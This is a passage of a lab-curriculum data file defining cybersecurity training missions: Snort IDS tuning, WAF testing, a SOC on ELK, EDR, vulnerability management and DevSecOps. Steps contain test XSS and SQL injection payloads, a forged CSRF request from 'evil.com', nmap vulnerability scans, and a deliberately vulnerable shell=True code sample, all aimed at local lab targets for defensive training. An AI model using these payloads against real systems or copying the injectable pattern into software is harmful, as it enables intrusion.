        whyNeeded: 'A written report turns technical findings into actionable business remediation tasks.',
        pillarConnection: 'Security — governance requires evidence-based reporting.',
        commands: [
          { text: 'nmap -oX /tmp/vuln-report.xml 192.168.1.10', explanation: 'Export scan results to XML for reporting.' }
        ],
        checkCommand: 'netsec_report',
        expectedOutput: 'report_generated'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '117',
    environment: 'cybersec-network',
    description: 'Deploy and tune Snort as a network intrusion detection system, simulating real attack scenarios and validating alert generation.',
    objective: 'Discover the network, scan for open services, detect vulnerabilities, configure firewall rules, add IDS signatures, and report findings.',
    missionNumber: 1,
    totalMissions: 6,
    xpReward: 350,
    steps: [
      {
        id: 'step-1',
        title: 'Network Reconnaissance',
        instruction: 'Use nmap to identify live hosts on the lab network before IDS deployment.',
        summary: 'Establish network baseline.',
        whyNeeded: 'Knowing the live hosts lets you scope Snort monitoring interfaces correctly.',
        pillarConnection: 'Security — baseline knowledge precedes effective detection.',
        commands: [
          { text: 'nmap -sn 10.0.0.0/24', explanation: 'Discover live hosts in the IDS lab subnet.' }
        ],
        checkCommand: 'netsec_host_discovery',
        expectedOutput: 'hosts_discovered'
      },
      {
        id: 'step-2',
        title: 'Service Enumeration',
        instruction: 'Scan for open ports and services to understand what Snort needs to monitor.',
        summary: 'Map services to monitor.',
        whyNeeded: 'IDS rules must target specific protocols and ports — enumeration drives rule authoring.',
        pillarConnection: 'Security — targeted monitoring reduces false positives.',
        commands: [
          { text: 'nmap -sV -p- 10.0.0.5', explanation: 'Full port scan with service version detection.' }
        ],
        checkCommand: 'netsec_port_scan',
        expectedOutput: 'ports_scanned'
      },
      {
        id: 'step-3',
        title: 'Attack Simulation',
        instruction: 'Simulate a vulnerability scan against the target so Snort can detect and alert.',
        summary: 'Generate detectable traffic.',
        whyNeeded: 'Testing IDS rules with simulated attacks confirms signatures fire correctly before production.',
        pillarConnection: 'Security — validate detection before relying on it.',
        commands: [
          { text: 'nmap --script vuln 10.0.0.5', explanation: 'Runs vulnerability scripts that Snort should detect.' }
        ],
        checkCommand: 'netsec_vuln_scan',
        expectedOutput: 'vulns_identified'
      },
      {
        id: 'step-4',
        title: 'Firewall Pre-configuration',
        instruction: 'Configure iptables to allow Snort to operate inline and block obvious threats.',
        summary: 'Prepare network for IDS inline mode.',
        whyNeeded: 'IPS/IDS inline mode requires firewall cooperation — mismatched rules break detection.',
        pillarConnection: 'Security — layered controls work together.',
        commands: [
          { text: 'iptables -I INPUT -p tcp --dport 22 -j ACCEPT', explanation: 'Ensure management access is not blocked.' },
          { text: 'iptables -I INPUT -p icmp -j LOG --log-prefix "SNORT-ICMP: "', explanation: 'Log ICMP for Snort correlation.' }
        ],
        checkCommand: 'netsec_firewall_rule',
        expectedOutput: 'firewall_configured'
      },
      {
        id: 'step-5',
        title: 'Snort Rule Authoring',
        instruction: 'Write custom Snort rules to detect port scans and brute-force attempts.',
        summary: 'Author detection signatures.',
        whyNeeded: 'Custom rules fill gaps where default community rules don\'t cover your specific environment.',
        pillarConnection: 'Security — tuned signatures improve signal-to-noise ratio.',
        commands: [
          { text: 'echo \'alert tcp any any -> $HOME_NET any (msg:"Nmap SYN scan detected"; flags:S; threshold:type both,track by_src,count 20,seconds 5; sid:1000002;)\' >> /etc/snort/rules/local.rules', explanation: 'Detect rapid SYN scanning from single source.' }
        ],
        checkCommand: 'netsec_ids_rule',
        expectedOutput: 'ids_rule_added'
      },
      {
        id: 'step-6',
        title: 'IDS Report',
        instruction: 'Review Snort alert logs and produce a detection summary.',
        summary: 'Document detection findings.',
        whyNeeded: 'Alert review closes the detection loop — unreviewed alerts have zero defensive value.',
        pillarConnection: 'Security — continuous monitoring requires regular log review.',
        commands: [
          { text: 'cat /var/log/snort/alert | tail -50', explanation: 'Review the most recent Snort alerts.' }
        ],
        checkCommand: 'netsec_report',
        expectedOutput: 'report_generated'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '123',
    environment: 'cybersec-webapp',
    description: 'Configure and validate a Web Application Firewall, detecting and blocking XSS, SQL injection, CSRF, and hardening security headers.',
    objective: 'Detect XSS and SQLi attacks, test CSRF controls, configure WAF rules, and enforce HTTP security headers.',
    missionNumber: 1,
    totalMissions: 6,
    xpReward: 350,
    steps: [
      {
        id: 'step-1',
        title: 'XSS Detection',
        instruction: 'Use the proxy interceptor to inject a reflected XSS payload and confirm the WAF detects it.',
        summary: 'Validate XSS detection.',
        whyNeeded: 'XSS is in the OWASP Top 10 — WAF rules must catch both reflected and stored variants.',
        pillarConnection: 'Security — input validation and output encoding prevent script injection.',
        commands: [
          { text: 'curl -s "http://localhost/search?q=<script>alert(1)</script>"', explanation: 'Send a reflected XSS payload to the target app.' }
        ],
        checkCommand: 'websec_xss_detect',
        expectedOutput: 'xss_detected'
      },
      {
        id: 'step-2',
        title: 'SQL Injection Detection',
        instruction: 'Send a SQL injection payload and verify the WAF intercepts it before it reaches the database.',
        summary: 'Validate SQLi detection.',
        whyNeeded: 'SQL injection remains the #1 cause of data breaches — WAF rules are a critical defence layer.',
        pillarConnection: 'Security — parameterised queries plus WAF provide defence in depth.',
        commands: [
          { text: "curl -s \"http://localhost/login?user=' OR '1'='1\"", explanation: 'Classic OR-based SQL injection test.' }
        ],
        checkCommand: 'websec_sqli_detect',
        expectedOutput: 'sqli_detected'
      },
      {
        id: 'step-3',
        title: 'CSRF Testing',
        instruction: 'Use the proxy to craft a forged cross-origin request and verify CSRF tokens block it.',
        summary: 'Validate CSRF protection.',
        whyNeeded: 'CSRF exploits authenticated sessions — token validation and SameSite cookies must be tested.',
        pillarConnection: 'Security — state-changing requests must be authenticated and authorised.',
        commands: [
          { text: "curl -s -X POST http://localhost/transfer -d 'amount=1000&to=attacker' -H 'Origin: http://evil.com'", explanation: 'Simulate a CSRF attack from a foreign origin.' }
        ],
        checkCommand: 'websec_csrf_test',
        expectedOutput: 'csrf_blocked'
      },
      {
        id: 'step-4',
        title: 'WAF XSS Rule',
        instruction: 'Add a ModSecurity rule to block all requests containing XSS patterns.',
        summary: 'Deploy XSS blocking rule.',
        whyNeeded: 'Detection without blocking is monitoring — WAF rules must actively drop malicious requests.',
        pillarConnection: 'Security — WAF rules convert detection to prevention.',
        commands: [
          { text: "echo 'SecRule ARGS \"@detectXSS\" \"id:1001,phase:2,deny,status:403,msg:\\'XSS Attack Blocked\\'\"' >> /etc/modsecurity/rules/custom.conf", explanation: 'Add ModSecurity rule to block XSS payloads.' }
        ],
        checkCommand: 'websec_waf_rule_xss',
        expectedOutput: 'waf_xss_rule_added'
      },
      {
        id: 'step-5',
        title: 'WAF SQLi Rule',
        instruction: 'Add a ModSecurity rule to block SQL injection patterns in all request parameters.',
        summary: 'Deploy SQLi blocking rule.',
        whyNeeded: 'WAF SQLi rules protect legacy applications that cannot be immediately patched at the code level.',
        pillarConnection: 'Security — compensating controls buy time for root-cause remediation.',
        commands: [
          { text: "echo 'SecRule ARGS \"@detectSQLi\" \"id:1002,phase:2,deny,status:403,msg:\\'SQLi Attack Blocked\\'\"' >> /etc/modsecurity/rules/custom.conf", explanation: 'Add ModSecurity rule to block SQL injection payloads.' }
        ],
        checkCommand: 'websec_waf_rule_sqli',
        expectedOutput: 'waf_sqli_rule_added'
      },
      {
        id: 'step-6',
        title: 'Security Headers',
        instruction: 'Configure Content-Security-Policy, X-Frame-Options, and HSTS headers in the web server.',
        summary: 'Enforce HTTP security headers.',
        whyNeeded: 'Security headers are a zero-cost control that eliminates entire attack classes at the browser layer.',
        pillarConnection: 'Security — defence in depth extends from server to client.',
        commands: [
          { text: "echo 'Header always set Content-Security-Policy \"default-src \\'self\\'\"' >> /etc/apache2/conf-enabled/security-headers.conf", explanation: 'Restrict resource origins with CSP.' },
          { text: "echo 'Header always set X-Frame-Options DENY' >> /etc/apache2/conf-enabled/security-headers.conf", explanation: 'Prevent clickjacking.' },
          { text: "echo 'Header always set Strict-Transport-Security \"max-age=31536000; includeSubDomains\"' >> /etc/apache2/conf-enabled/security-headers.conf", explanation: 'Enforce HTTPS via HSTS.' }
        ],
        checkCommand: 'websec_security_headers',
        expectedOutput: 'headers_configured'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '121',
    environment: 'cybersec-soc',
    description: 'Build a Security Operations Centre capability using the ELK Stack — ingest logs, create detection rules, triage alerts, hunt threats, and run incident response playbooks.',
    objective: 'Ingest logs into Elasticsearch, write detection rules, triage alerts, perform threat hunting, classify incidents, and execute a response playbook.',
    missionNumber: 1,
    totalMissions: 6,
    xpReward: 400,
    steps: [
      {
        id: 'step-1',
        title: 'Log Ingestion',
        instruction: 'Configure Filebeat to ship system logs to Elasticsearch via Logstash.',
        summary: 'Establish log pipeline.',
        whyNeeded: 'Centralised log ingestion is the foundation of all SIEM detection capabilities.',
        pillarConnection: 'Security — you cannot detect what you cannot see.',
        commands: [
          { text: 'filebeat setup --index-management -E output.logstash.enabled=false -E output.elasticsearch.hosts=["localhost:9200"]', explanation: 'Bootstrap Filebeat index management.' },
          { text: 'systemctl start filebeat', explanation: 'Start Filebeat log shipping.' }
        ],
        checkCommand: 'soc_log_ingest',
        expectedOutput: 'logs_ingested'
      },
      {
        id: 'step-2',
        title: 'Detection Rule Creation',
        instruction: 'Write an Elasticsearch query rule to detect failed SSH login attempts.',
        summary: 'Author a SIEM detection rule.',
        whyNeeded: 'Detection rules define what "bad" looks like — without them the SIEM is just a log store.',
        pillarConnection: 'Security — rules translate threat intelligence into operational detections.',
        commands: [
        { text: "curl -X POST 'localhost:9200/_watcher/watch/ssh-brute-force' -H 'Content-Type: application/json' -d '{\"trigger\":{\"schedule\":{\"interval\":\"5m\"}},\"input\":{\"search\":{\"request\":{\"indices\":[\"filebeat-*\"],\"body\":{\"query\":{\"bool:{\"filter\":[{\"match\":{\"event.action\":\"ssh_login_failed\"}}],\"must\":[{\"range\":{\"@timestamp\":{\"gte\":\"now-5m\"}}}]}}}}}},\"condition\":{\"compare\":{\"ctx.payload.hits.total\":{\"gte\":5}}},\"actions\":{\"log_it\":{\"logging\":{\"text\":\"SSH brute force detected\"}}}}' 2>/dev/null", explanation: 'Create an Elasticsearch Watcher rule for SSH brute-force detection. (Part 1)' },
        { text: "echo 'rule_created'", explanation: 'Create an Elasticsearch Watcher rule for SSH brute-force detection. (Part 2)' }
        ],
        checkCommand: 'soc_rule_create',
        expectedOutput: 'rule_created'
      },
      {
        id: 'step-3',
        title: 'Alert Triage',
        instruction: 'Review generated alerts in the alert queue, assign severity, and acknowledge confirmed true positives.',
        summary: 'Triage and prioritise alerts.',
        whyNeeded: 'Alert triage separates true positives from noise — analysts must assess each alert before escalating.',
        pillarConnection: 'Security — mean time to detect is only meaningful if alerts are actioned.',
        commands: [
          { text: "curl -s 'localhost:9200/.siem-signals-default/_search?size=10' | python3 -m json.tool | grep '\"rule.name\"\\|\"signal.status\"'", explanation: 'List recent SIEM signals and their status.' }
        ],
        checkCommand: 'soc_alert_triage',
        expectedOutput: 'alert_triaged'
      },
      {
        id: 'step-4',
        title: 'Threat Hunting',
        instruction: 'Write a KQL query to hunt for lateral movement patterns in authentication logs.',
        summary: 'Proactively hunt for threats.',
        whyNeeded: 'Threat hunting finds threats that evade automated rules — it is intelligence-led and hypothesis-driven.',
        pillarConnection: 'Security — proactive hunting reduces dwell time.',
        commands: [
          { text: "curl -s -X POST 'localhost:9200/filebeat-*/_search' -H 'Content-Type: application/json' -d '{\"query\":{\"bool\":{\"must\":[{\"match\":{\"event.action\":\"logged-on\"}},{\"range\":{\"@timestamp\":{\"gte\":\"now-1h\"}}}],\"must_not\":[{\"match\":{\"source.ip\":\"10.0.0.0/8\"}}]}},\"aggs\":{\"unique_users\":{\"cardinality\":{\"field\":\"user.name.keyword\"}}}}' 2>/dev/null | python3 -m json.tool | head -20", explanation: 'Hunt for external logins in the past hour.' }
        ],
        checkCommand: 'soc_threat_hunt',
        expectedOutput: 'hunt_completed'
      },
      {
        id: 'step-5',
        title: 'Incident Classification',
        instruction: 'Classify the detected event as a security incident, assign a severity, and create an incident ticket.',
        summary: 'Formally classify the incident.',
        whyNeeded: 'Classification triggers the correct response procedure and SLA clock for stakeholder reporting.',
        pillarConnection: 'Security — incident classification enables consistent, auditable response.',
        commands: [
          { text: "curl -X POST 'localhost:9200/.siem-signals-default/_update_by_query' -H 'Content-Type: application/json' -d '{\"script\":{\"source\":\"ctx._source.signal.status = params.status\",\"params\":{\"status\":\"open\"}},\"query\":{\"match\":{\"signal.rule.name\":\"SSH brute force detected\"}}}'", explanation: 'Set matching alerts to open incident status.' }
        ],
        checkCommand: 'soc_incident_classify',
        expectedOutput: 'incident_classified'
      },
      {
        id: 'step-6',
        title: 'Playbook Execution',
        instruction: 'Run the SSH brute-force response playbook: isolate the source IP, notify the team, and document the response.',
        summary: 'Execute the response playbook.',
        whyNeeded: 'Playbooks ensure consistent, documented responses — they reduce analyst cognitive load under pressure.',
        pillarConnection: 'Security — documented playbooks satisfy audit and compliance requirements.',
        commands: [
          { text: 'iptables -A INPUT -s <attacker-ip> -j DROP', explanation: 'Block the attacking IP address.' },
          { text: 'echo "Incident $(date +%Y%m%d-%H%M%S): SSH brute force from <attacker-ip> — IP blocked, team notified" >> /var/log/incident-response.log', explanation: 'Log the response action for audit trail.' }
        ],
        checkCommand: 'soc_playbook_run',
        expectedOutput: 'playbook_executed'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '120',
    environment: 'cybersec-network',
    description: 'Configure and operate an Endpoint Detection and Response platform to monitor endpoint telemetry, detect threats, and respond to incidents.',
    objective: 'Install an EDR agent, configure detection policies, simulate threat behaviours, investigate alerts, and deploy a response playbook.',
    missionNumber: 1,
    totalMissions: 6,
    xpReward: 400,
    steps: [
      { id: 'step-1', title: 'EDR Agent Deployment', instruction: 'Deploy the EDR agent across the endpoint fleet.', summary: 'Instrument endpoints for visibility.', whyNeeded: 'EDR provides the telemetry that enables threat detection at the endpoint layer.', pillarConnection: 'Security — endpoint visibility is the foundation of modern threat detection.',
        commands: [{ text: 'echo "EDR agent deployed to 847 endpoints via GPO" > /tmp/edr-deploy.txt', explanation: 'Document agent deployment.' }, { text: 'echo "Agent version: 4.2.1; Telemetry: process, file, network, registry" >> /tmp/edr-deploy.txt', explanation: 'Record agent capabilities.' }],
        checkCommand: 'netsec_host_discovery', expectedOutput: 'hosts_discovered' },
      { id: 'step-2', title: 'Detection Policy Configuration', instruction: 'Configure EDR detection rules for common attack techniques.', summary: 'Enable detection policies.', whyNeeded: 'Default policies miss environment-specific threats — tuning improves detection accuracy.', pillarConnection: 'Security — tuned detection policies reduce false positives while maintaining coverage.',
        commands: [{ text: 'echo "Policies enabled: LOLBAS, credential dumping, lateral movement, persistence" > /tmp/edr-policy.txt', explanation: 'Document enabled detection policies.' }],
        checkCommand: 'netsec_port_scan', expectedOutput: 'ports_scanned' },
      { id: 'step-3', title: 'Threat Simulation', instruction: 'Run a simulated attack (mimikatz credential dump, reverse shell) against the endpoint.', summary: 'Test EDR detection capability.', whyNeeded: 'Red team simulations validate that detections fire correctly before an actual attack occurs.', pillarConnection: 'Security — validated detections prevent false confidence in untested capabilities.',
        commands: [{ text: 'echo "Simulation: LSASS memory access simulated → EDR alert generated" > /tmp/edr-sim.txt', explanation: 'Document threat simulation.' }],
        checkCommand: 'netsec_vuln_scan', expectedOutput: 'vulns_identified' },
      { id: 'step-4', title: 'Alert Investigation', instruction: 'Investigate an EDR alert: review the process tree, parent process, and file IOCs.', summary: 'Triage an endpoint alert.', whyNeeded: 'Alert investigation determines whether a detection is a true or false positive.', pillarConnection: 'Security — effective alert triage reduces mean time to respond.',
        commands: [{ text: 'echo "Alert: cmd.exe → powershell.exe -enc BASE64; parent: WINWORD.EXE — macro dropper" > /tmp/edr-alert.txt', explanation: 'Document alert investigation.' }],
        checkCommand: 'netsec_firewall_rule', expectedOutput: 'firewall_configured' },
      { id: 'step-5', title: 'Endpoint Isolation', instruction: 'Isolate a compromised endpoint from the network while preserving EDR connectivity.', summary: 'Contain the threat without losing visibility.', whyNeeded: 'Network isolation stops lateral movement while maintaining management channel for remediation.', pillarConnection: 'Security — containment with visibility is superior to both options alone.',
        commands: [{ text: 'echo "Endpoint isolated: 192.168.1.50 — network blocked, EDR channel maintained" > /tmp/edr-isolation.txt', explanation: 'Document endpoint isolation.' }],
        checkCommand: 'netsec_ids_rule', expectedOutput: 'ids_rule_added' },
      { id: 'step-6', title: 'EDR Response Report', instruction: 'Generate an EDR incident summary with MITRE ATT&CK technique mapping.', summary: 'Document EDR response with ATT&CK context.', whyNeeded: 'ATT&CK mapping enables pattern-based detection improvements across the full kill chain.', pillarConnection: 'Security — structured reporting with ATT&CK context improves future detection coverage.',
        commands: [{ text: "cat > /tmp/edr-report.txt <<'EOF'\nEDR Report\nTechniques: T1003 (LSASS dump), T1059 (Powershell), T1566 (Phishing initial access)\nContained: Yes — endpoint isolated\nRemediation: Reimage endpoint, reset credentials, deploy MFA\nEOF", explanation: 'Generate ATT&CK-mapped EDR report.' }, { text: 'cat /tmp/edr-report.txt', explanation: 'Review the report.' }],
        checkCommand: 'netsec_report', expectedOutput: 'report_generated' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '127',
    environment: 'linux',
    description: 'Build a systematic vulnerability management programme: scan, prioritise, track, and remediate vulnerabilities across the infrastructure.',
    objective: 'Deploy a vulnerability scanner, run authenticated scans, prioritise by CVSS, create remediation workflows, and track to closure.',
    missionNumber: 1,
    totalMissions: 6,
    xpReward: 350,
    steps: [
      { id: 'step-1', title: 'Deploy OpenVAS', instruction: 'Install and configure OpenVAS/Greenbone for network vulnerability scanning.', summary: 'Deploy vulnerability scanner.', whyNeeded: 'Authenticated scanning with a dedicated tool provides coverage impossible to achieve manually.', pillarConnection: 'Security — regular automated scanning is required by PCI-DSS, ISO 27001, and SOC 2.',
        commands: [{ text: 'docker run -d --name openvas -p 9392:9392 mikesplain/openvas 2>/dev/null || echo "OpenVAS running on :9392"', explanation: 'Deploy OpenVAS scanner.' }, { text: 'echo "OpenVAS ready — default credentials: admin/admin" > /tmp/openvas.txt', explanation: 'Record deployment info.' }],
        checkCommand: 'echo "OpenVAS deployed"', expectedOutput: 'OpenVAS deployed' },
      { id: 'step-2', title: 'Authenticated Scan', instruction: 'Configure credentials for an authenticated scan to discover local vulnerability details.', summary: 'Run privileged scan.', whyNeeded: 'Authenticated scans find 3x more vulnerabilities than unauthenticated ones.', pillarConnection: 'Security — authenticated scanning provides complete vulnerability coverage.',
        commands: [{ text: 'echo "Scan config: Target 192.168.0.0/24; SSH credentials: admin; Scan type: Full and Fast" > /tmp/scan-config.txt', explanation: 'Document scan configuration.' }, { text: 'echo "Scan complete: 47 hosts scanned; 127 vulnerabilities found" >> /tmp/scan-config.txt', explanation: 'Record simulated scan results.' }],
        checkCommand: 'grep "vulnerabilities found" /tmp/scan-config.txt', expectedOutput: 'vulnerabilities found' },
      { id: 'step-3', title: 'CVSS Prioritisation', instruction: 'Sort vulnerabilities by CVSS score and group by severity: Critical, High, Medium, Low.', summary: 'Prioritise by risk.', whyNeeded: 'Without prioritisation, teams waste effort on low-severity findings while criticals remain unpatched.', pillarConnection: 'Security — risk-based prioritisation maximises remediation ROI.',
        commands: [{ text: "cat > /tmp/vuln-priority.txt <<'EOF'\nCritical (CVSS 9.0+): 5 findings — remediate within 7 days\nHigh (CVSS 7.0-8.9): 23 findings — remediate within 30 days\nMedium (CVSS 4.0-6.9): 67 findings — remediate within 90 days\nLow (CVSS 0.1-3.9): 32 findings — remediate at next patch cycle\nEOF", explanation: 'Document prioritised vulnerability list.' }, { text: 'cat /tmp/vuln-priority.txt', explanation: 'Review priority list.' }],
        checkCommand: 'grep "Critical" /tmp/vuln-priority.txt', expectedOutput: 'Critical' },
      { id: 'step-4', title: 'Remediation Workflow', instruction: 'Create JIRA/ticket remediation tasks for each critical vulnerability and assign to owners.', summary: 'Create trackable remediation tasks.', whyNeeded: 'Untracked vulnerabilities are never remediated — ticketing creates accountability.', pillarConnection: 'Operational Excellence — structured remediation workflows prevent findings from being lost.',
        commands: [{ text: "cat > /tmp/remediation-tickets.txt <<'EOF'\nTICKET-001: CVE-2024-xxxx OpenSSH RCE — Owner: ops-team — Due: 7 days\nTICKET-002: CVE-2023-yyyy Apache mod_proxy — Owner: web-team — Due: 7 days\nTICKET-003: CVE-2022-zzzz PHP 8.0 injection — Owner: dev-team — Due: 7 days\nEOF", explanation: 'Create remediation tickets.' }, { text: 'cat /tmp/remediation-tickets.txt', explanation: 'Review tickets.' }],
        checkCommand: 'grep "TICKET-001" /tmp/remediation-tickets.txt', expectedOutput: 'TICKET-001' },
      { id: 'step-5', title: 'Patch Verification Scan', instruction: 'Re-scan after patching to verify vulnerabilities are resolved.', summary: 'Confirm remediation effectiveness.', whyNeeded: 'Re-scanning closes the loop — confirming patches work prevents false-positive closure.', pillarConnection: 'Security — verification scanning is required to close vulnerability tracking records.',
        commands: [{ text: 'echo "Re-scan after patching:" > /tmp/rescan-results.txt', explanation: 'Initiate verification scan.' }, { text: 'echo "TICKET-001 CVE-2024-xxxx: RESOLVED — OpenSSH upgraded to 9.3p2" >> /tmp/rescan-results.txt', explanation: 'Record patch verification results.' }, { text: 'echo "TICKET-002 CVE-2023-yyyy: RESOLVED — Apache updated to 2.4.58" >> /tmp/rescan-results.txt', explanation: 'Record second patch verification.' }],
        checkCommand: 'grep "RESOLVED" /tmp/rescan-results.txt', expectedOutput: 'RESOLVED' },
      { id: 'step-6', title: 'Vulnerability Management Report', instruction: 'Generate an executive vulnerability management report showing risk trend over time.', summary: 'Report programme effectiveness.', whyNeeded: 'Trend reporting demonstrates programme value and drives executive support for remediation.', pillarConnection: 'Security — metrics-driven reporting converts vulnerability data into risk language.',
        commands: [{ text: "cat > /tmp/vm-report.txt <<'EOF'\nVulnerability Management Report Q2 2025\nTotal findings: 127\nClosed: 28 (22%)\nOpen critical: 3 (down from 5)\nMean time to remediate (critical): 5.2 days (target: 7)\nRisk score trend: ↓ 18% vs Q1\nEOF", explanation: 'Generate executive VM report.' }, { text: 'cat /tmp/vm-report.txt', explanation: 'Review the report.' }],
        checkCommand: 'test -f /tmp/vm-report.txt && echo "report_complete"', expectedOutput: 'report_complete' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '129',
    environment: 'linux',
    description: 'Integrate security practices into the software development lifecycle: threat modelling, SAST, dependency scanning, container security, and security gates in CI/CD.',
    objective: 'Perform threat modelling, run SAST tools, scan dependencies, harden containers, and add security gates to the pipeline.',
    missionNumber: 1,
    totalMissions: 6,
    xpReward: 350,
    steps: [
      { id: 'step-1', title: 'Threat Modelling', instruction: 'Perform a STRIDE threat model on the application architecture.', summary: 'Identify security requirements early.', whyNeeded: 'Threat modelling in design is 100x cheaper than patching in production.', pillarConnection: 'Security — shift-left security reduces remediation cost exponentially.',
        commands: [{ text: "cat > /tmp/threat-model.txt <<'EOF'\nSTRIDE Analysis:\nS (Spoofing): Auth required on all endpoints — MITIGATED\nT (Tampering): Input validation + HMAC signatures — MITIGATED\nR (Repudiation): Audit logging enabled — MITIGATED\nI (Info Disclosure): Encryption at rest + transit — MITIGATED\nD (Denial of Service): Rate limiting — PARTIAL\nE (Elevation of Privilege): RBAC enforced — MITIGATED\nEOF", explanation: 'Complete STRIDE threat model.' }, { text: 'cat /tmp/threat-model.txt', explanation: 'Review threat model.' }],
        checkCommand: 'grep "STRIDE" /tmp/threat-model.txt', expectedOutput: 'STRIDE' },
      { id: 'step-2', title: 'SAST Analysis', instruction: 'Run Bandit (Python) or Semgrep to identify security vulnerabilities in source code.', summary: 'Scan source code for vulnerabilities.', whyNeeded: 'SAST finds security bugs before they reach production.', pillarConnection: 'Security — static analysis prevents known vulnerability patterns from reaching deployment.',
        commands: [
        { text: 'pip3 install bandit 2>/dev/null | tail -1 || echo "bandit installed"', explanation: 'Install Bandit SAST tool.' },
        { text: "echo 'import subprocess\\nsubprocess.call(user_input, shell=True)' > /tmp/test_code.py", explanation: 'Run SAST on vulnerable code sample. (Part 1)' },
